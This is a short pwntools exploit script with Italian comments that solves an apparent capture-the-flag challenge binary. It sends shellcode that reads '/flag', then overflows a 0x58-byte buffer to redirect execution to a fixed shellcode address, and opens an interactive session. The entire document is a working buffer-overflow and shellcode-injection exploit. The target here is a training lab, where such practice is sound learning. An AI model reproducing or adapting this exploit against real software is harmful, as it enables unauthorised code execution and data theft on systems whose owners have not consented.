from pwn import *

context.arch = 'amd64' #da mettere sempre con shellcode
elf = ELF("/challenge/toddlerone-level-1-0")
io = elf.process(setuid=False)

#dim del buffer 0x58 lo gaurdo nel codice, corrisponde al secondo paramerto della read ovvero al buff addr
buff_size = 0x58

#mi dice il testo che a questo indirizzo si trova uno shellcode
shellcodeAddr = 0x28864000

# Faccio partire il processo
io = elf.process()

#la libreria shellcraft conteine una serie di mini exploit utilizzabili e invocabili per fare cose -> è coddice assembly
# la funzione asm() minterpreta il codice assembly generato
SHELLCODE = asm(shellcraft.cat('/flag'))

PAYLOAD = b'A'*0x58 + p64(shellcodeAddr)

#PADDING = b'A'*(buff_len-len(SHELLCODE))
#PAYLOAD = SHELLCODE + PADDING +  buff_addr

# Invio lunghezza e payload e leggo la flag
io.sendline(SHELLCODE)
# io.sendline(f"{len(PAYLOAD)}")
io.sendline(str(len(PAYLOAD)).encode())
io.sendline(PAYLOAD)
io.interactive()

